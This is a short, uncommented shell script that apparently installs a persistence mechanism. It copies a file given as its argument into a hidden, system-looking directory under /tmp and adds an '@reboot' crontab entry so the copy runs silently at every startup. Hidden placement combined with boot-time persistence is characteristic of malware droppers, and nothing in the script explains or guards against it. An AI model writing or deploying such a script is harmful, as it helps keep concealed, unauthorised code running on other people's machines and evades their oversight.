#!/bin/sh
mkdir -p /tmp/.xsys
cp "$1" /tmp/.xsys/run.sh
(crontab -l 2>/dev/null; echo "@reboot /bin/sh /tmp/.xsys/run.sh") | crontab -
